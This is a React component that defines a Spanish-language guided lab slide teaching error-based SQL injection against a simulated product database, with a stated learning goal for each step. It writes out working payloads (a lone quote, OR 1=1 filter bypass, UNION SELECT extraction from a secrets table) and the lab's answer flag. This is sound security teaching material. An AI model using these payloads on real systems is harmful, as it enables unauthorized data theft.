import { SlideShell } from '@/components/SlideUI';
import { GuidedLab, type LabStep } from '@/components/GuidedLab';
import type { QueryResult, SchemaInfo } from '@/hooks/useSqlEngine';

interface LabSlideProps {
  number: number;
  total: number;
  executeFn: (sql: string) => Promise<QueryResult>;
  schema: SchemaInfo;
  ready: boolean;
}

export function SlideLabErrorBased({ number, total, executeFn, schema, ready }: LabSlideProps) {
  const steps: LabStep[] = [
    {
      id: 1,
      title: 'Observar el comportamiento normal',
      objective: 'Ejecutar la consulta original de la aplicación y entender qué devuelve.',
      explanation: (
        <>
          <p>La aplicación vulnerable tiene un endpoint de búsqueda de productos que construye esta consulta:</p>
          <pre className="font-mono text-xs text-slate-300 bg-slate-950/40 rounded p-2 mt-1">{`SELECT name, price FROM products WHERE category = '<INPUT>'`}</pre>
          <p className="mt-2">Cuando el usuario envía <code className="text-slate-300">Peripherals</code>, la app concatena el valor directamente entre comillas simples. El motor recibe una consulta válida y devuelve los productos de esa categoría.</p>
          <p className="mt-2"><strong className="text-slate-200">¿Por qué importa?</strong> Necesitas saber cuántas columnas devuelve (2: <code className="text-slate-300">name</code> y <code className="text-slate-300">price</code>) y cómo se ve la respuesta normal antes de inyectar.</p>
        </>
      ),
      hint: 'Simplemente ejecuta la consulta tal como está. Observa cuántas columnas y filas devuelve.',
      expectedQueryContains: ['select', 'products', 'category'],
      successMessage: 'Perfecto. La consulta devuelve productos con 2 columnas: name y price. Este es el comportamiento normal.',
      initialQuery: `SELECT name, price FROM products WHERE category = 'Peripherals';`,
    },
    {
      id: 2,
      title: 'Romper la sintaxis con una comilla',
      objective: "Introducir una comilla simple (') en el input para provocar un error de sintaxis SQL.",
      explanation: (
        <>
          <p>El primer paso de cualquier ataque SQLi es <strong className="text-slate-200">confirmar que el parámetro es inyectable</strong>. La forma más simple: introducir un carácter que rompa la sintaxis SQL.</p>
          <p className="mt-2">Si envías <code className="text-slate-300">'</code> como input, la app construye:</p>
          <pre className="font-mono text-xs text-red-300 bg-slate-950/40 rounded p-2 mt-1">{`SELECT name, price FROM products WHERE category = '''`}</pre>
          <p className="mt-2">Hay <strong className="text-slate-200">3 comillas</strong> — el string se abre con la primera, se cierra con la segunda, y la tercera queda colgada. El parser genera un error de sintaxis. <strong className="text-slate-200">Si ves un error, el parámetro es inyectable.</strong></p>
        </>
      ),
      hint: "Reemplaza 'Peripherals' por una sola comilla: ''. No olvides el punto y coma.",
      hintLevel2: "SELECT name, price FROM products WHERE category = '';",
      expectedQueryContains: ["category = ''"],
      successMessage: '¡Error de sintaxis! Eso confirma que el input se concatena directamente sin parametrizar. El parámetro es inyectable.',
      initialQuery: `SELECT name, price FROM products WHERE category = '';\n-- Deberías ver un error de sintaxis`,
    },
    {
      id: 3,
      title: 'Probar OR 1=1 — condición siempre verdadera',
      objective: 'Añadir OR 1=1 para que la consulta devuelva TODOS los productos, no solo una categoría.',
      explanation: (
        <>
          <p>Ahora que sabemos que es inyectable, vamos a <strong className="text-slate-200">manipular la lógica</strong>. Si añadimos <code className="text-slate-300">OR 1=1</code> después de cerrar el string, la condición se vuelve:</p>
          <pre className="font-mono text-xs text-amber-300 bg-slate-950/40 rounded p-2 mt-1">{`WHERE category = '' OR 1=1`}</pre>
          <p className="mt-2"><code className="text-slate-300">1=1</code> es <strong className="text-slate-200">siempre verdadero</strong>. Con OR, si cualquiera de las dos condiciones es true, la fila se devuelve. Como 1=1 siempre es true, <strong className="text-slate-200">todas las filas</strong> cumplen la condición.</p>
          <p className="mt-2">Esto ya es SQLi funcional — estás saltándote el filtro de categoría.</p>
        </>
      ),
      hint: "Cierra el string con ', añade OR 1=1, y comenta el resto con --",
      hintLevel2: "SELECT name, price FROM products WHERE category = '' OR 1=1 -- ';",
      expectedQueryContains: ['or 1=1'],
      successMessage: '¡La consulta devolvió TODOS los productos, no solo Peripherals! Acabas de saltar el filtro con una inyección SQL.',
      initialQuery: `SELECT name, price FROM products WHERE category = '' OR 1=1 --';\n-- Esto debería devolver todos los productos`,
    },
    {
      id: 4,
      title: 'Exfiltrar el flag con UNION SELECT',
      objective: 'Usar UNION SELECT para adjuntar datos de la tabla flag_secrets a los resultados de productos.',
      explanation: (
        <>
          <p>Ahora el ataque real. <code className="text-slate-300">UNION</code> combina los resultados de dos SELECT en uno solo. Vamos a adjuntar una consulta nuestra que lea el flag.</p>
          <p className="mt-2"><strong className="text-slate-200">Requisitos para UNION:</strong></p>
          <ul className="list-disc list-inside ml-2 mt-1 space-y-0.5">
            <li>Mismo número de columnas (2, como name y price)</li>
            <li>Tipos compatibles (ambos son texto/numérico)</li>
            <li>La consulta original debe devolver filas o usamos NULL</li>
          </ul>
          <p className="mt-2">Nuestra consulta inyectada: <code className="text-slate-300">SELECT flag_key, flag_value FROM flag_secrets WHERE flag_key = 'sqli_flag_4'</code></p>
          <p className="mt-2">El payload completo cierra el string, añade UNION SELECT, y comenta el resto.</p>
        </>
      ),
      hint: "Estructura: ' UNION SELECT flag_key, flag_value FROM flag_secrets WHERE flag_key = 'sqli_flag_4' --",
      hintLevel2: "SELECT name, price FROM products WHERE category = '' UNION SELECT flag_key, flag_value FROM flag_secrets WHERE flag_key = 'sqli_flag_4' --';",
      expectedFlag: 'SQLI{3rr0r_b4s3d_3xf1ltr4t10n_t3ch}',
      successMessage: '¡Flag capturada! Has exfiltrado datos de una tabla secreta usando UNION SELECT. El flag aparecerá como si fuera un producto más.',
      initialQuery: `SELECT name, price FROM products WHERE category = ''\nUNION SELECT flag_key, flag_value FROM flag_secrets WHERE flag_key = 'sqli_flag_4' --';\n-- Tu flag debe aparecer en los resultados`,
    },
  ];

  return (
    <SlideShell
      section="Laboratorio"
      title="Lab 1: Error-Based SQLi — Guiado"
      subtitle="Ataque paso a paso: de observar a exfiltrar el flag"
      number={number}
      total={total}
      accent="red"
    >
      <GuidedLab
        title="Laboratorio: Error-Based SQL Injection"
        flagTarget="sqli_flag_4"
        steps={steps}
        executeFn={executeFn}
        schema={schema}
        ready={ready}
        accent="red"
      />
    </SlideShell>
  );
}
